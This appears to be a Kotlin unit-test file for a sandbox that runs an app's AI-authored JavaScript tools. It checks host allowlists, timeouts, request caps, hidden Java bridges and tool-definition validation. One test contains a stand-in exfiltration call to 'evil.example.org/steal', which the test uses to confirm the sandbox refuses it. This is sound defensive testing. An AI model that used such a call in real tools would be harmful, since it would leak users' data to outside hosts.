package io.bigmoeonedge.app.tools

import org.json.JSONArray
import org.json.JSONObject
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertNotNull
import org.junit.Assert.assertNull
import org.junit.Assert.assertTrue
import org.junit.Assert.fail
import org.junit.Test

/** DarkProof: the sandbox the model's own tools run in, their checks, and the search providers' parsers. */
class ScriptToolsTest {
    private fun tool(code: String, hosts: List<String> = listOf("api.example.com")) = CustomTool(
        name = "test_tool", description = "t", parameters = JSONObject().put("type", "object"), hosts = hosts, code = code,
    )

    private val fake = ScriptRunner.Net { r -> Web.Page(200, "application/json", """{"price": 2650.5, "asked": "${r.url}"}""", r.url) }

    @Test fun aToolRunsWithItsArgumentsAndReturnsJson() {
        val r = ScriptRunner.run(tool("function run(args) { return { twice: args.n * 2, hi: 'hi ' + args.who }; }"), JSONObject().put("n", 21).put("who", "Alex"), fake)
        assertTrue(r.text, r.ok)
        assertEquals(JSONObject("""{"twice":42,"hi":"hi Alex"}""").toString(), JSONObject(r.text).toString())
    }

    @Test fun anApprovedHostIsReached() {
        val r = ScriptRunner.run(
            tool("function run(a) { var res = http.get('https://api.example.com/q?s=' + a.s); return JSON.parse(res.body).price + ' ' + res.status; }"),
            JSONObject().put("s", "xauusd"), fake,
        )
        assertEquals("2650.5 200", r.text)
    }

    @Test fun aSubdomainOfAnApprovedHostIsReached() {
        val r = ScriptRunner.run(tool("function run() { return http.get('https://eu.api.example.com/x').status; }"), JSONObject(), fake)
        assertEquals("200", r.text)
    }

    @Test fun anotherHostIsRefusedAsAPlainJavaScriptError() {
        var called = false
        val net = ScriptRunner.Net { r -> called = true; Web.Page(200, "", "", r.url) }
        val r = ScriptRunner.run(
            tool("function run() { try { http.get('https://evil.example.org/steal'); return 'reached'; } catch (e) { return 'refused: ' + e.message + ' / ' + typeof e.javaException; } }"),
            JSONObject(), net,
        )
        assertFalse("the network was not asked", called)
        assertTrue(r.text, r.text.startsWith("refused: ") && r.text.contains("approved hosts"))
        assertTrue(r.text, r.text.endsWith("undefined"))
    }

    @Test fun noJavaIsVisible() {
        val r = ScriptRunner.run(tool("function run() { return [typeof java, typeof Packages, typeof JavaAdapter, typeof importPackage].join(','); }"), JSONObject(), fake)
        assertEquals("undefined,undefined,undefined,undefined", r.text)
    }

    @Test fun aRunawayLoopIsStopped() {
        val start = System.nanoTime()
        val r = ScriptRunner.run(tool("function run() { var i = 0; while (true) { i++; } }"), JSONObject(), fake, timeLimitMs = 1_500)
        assertFalse(r.ok)
        assertTrue(r.text, r.text.contains("out of time"))
        assertTrue("stopped near the limit", (System.nanoTime() - start) / 1_000_000 < 10_000)
    }

    @Test fun aLoopCannotCatchItsOwnTimeLimit() {
        val r = ScriptRunner.run(tool("function run() { while (true) { try { while (true) {} } catch (e) { } } }"), JSONObject(), fake, timeLimitMs = 1_000)
        assertFalse(r.ok)
        assertTrue(r.text, r.text.contains("out of time"))
    }

    @Test fun requestsPerRunAreCapped() {
        val r = ScriptRunner.run(tool("function run() { for (var i = 0; i < 20; i++) http.get('https://api.example.com/' + i); return 'all'; }"), JSONObject(), fake)
        assertFalse(r.ok)
        assertTrue(r.text, r.text.contains("more than ${ScriptRunner.MAX_REQUESTS} requests"))
    }

    @Test fun errorsSayTheLine() {
        val r = ScriptRunner.run(tool("function run() {\n  var x = null;\n  return x.y;\n}"), JSONObject(), fake)
        assertFalse(r.ok)
        assertTrue(r.text, r.text.contains("line 3"))
    }

    @Test fun codeIsCheckedBeforeItIsShown() {
        assertNull(ScriptRunner.check("function run(a) { return 1; }"))
        assertNotNull(ScriptRunner.check("var x = 1;"))
        assertTrue(ScriptRunner.check("function run( {")!!.contains("does not run"))
        assertNotNull(ScriptRunner.check("while(true){}; function run(){}"))
    }

    @Test fun definitionsAreValidated() {
        fun parse(o: String) = CustomTool.parse(JSONObject(o), "test")
        val ok = parse("""{"name":"gold_price","description":"d","hosts":["https://stooq.com/q", "API.Example.com"],"code":"function run(){}"}""")
        assertEquals(listOf("stooq.com", "api.example.com"), ok.hosts)
        assertEquals("object", ok.parameters.getString("type"))
        val stringParams = parse("""{"name":"x_tool","description":"d","parameters":"{\"type\":\"object\",\"properties\":{\"q\":{\"type\":\"string\"}}}","code":"function run(){}"}""")
        assertTrue(stringParams.parameters.getJSONObject("properties").has("q"))
        for (bad in listOf(
            """{"name":"web_search","description":"d","code":"x"}""",
            """{"name":"Bad Name","description":"d","code":"x"}""",
            """{"name":"ok_name","description":"d","hosts":["192.168.1.1"],"code":"x"}""",
            """{"name":"ok_name","description":"d","hosts":["*.example.com"],"code":"x"}""",
            """{"name":"ok_name","description":"","code":"x"}""",
            """{"name":"ok_name","description":"d","code":""}""",
        )) {
            try {
                parse(bad)
                fail("accepted: $bad")
            } catch (_: IllegalArgumentException) {
            }
        }
    }

    @Test fun theCatalogEntriesInTheRepositoryAreValidTools() {
        val dir = java.io.File("../../../darkproof/tools")
        if (!dir.isDirectory) return // run from elsewhere
        val index = JSONObject(java.io.File(dir, "index.json").readText()).getJSONArray("tools")
        assertTrue(index.length() >= 3)
        for (i in 0 until index.length()) {
            val e = index.getJSONObject(i)
            val file = java.io.File(dir, e.getString("url").substringAfterLast('/'))
            val t = CustomTool.parse(JSONObject(file.readText()), "catalog")
            assertEquals(e.getString("name"), t.name)
            assertNull(t.name, ScriptRunner.check(t.code))
        }
    }

    @Test fun providersParse() {
        val brave = Web.parseBrave("""{"web":{"results":[{"title":"Gold <strong>price</strong>","url":"https://a.com/x","description":"Spot &amp; futures"},{"title":"dup","url":"https://a.com/x"}]}}""")
        assertEquals(listOf(Web.Hit("Gold price", "https://a.com/x", "Spot & futures")), brave)
        val tavily = Web.parseTavily("""{"results":[{"title":"T","url":"https://t.com","content":"c"}]}""")
        assertEquals("https://t.com", tavily.single().url)
        val searx = Web.parseSearx("""{"results":[{"title":"S","url":"https://s.org","content":"snippet"},{"title":"no url"}]}""")
        assertEquals(1, searx.size)
        assertEquals(JSONArray().length(), 0)
    }
}
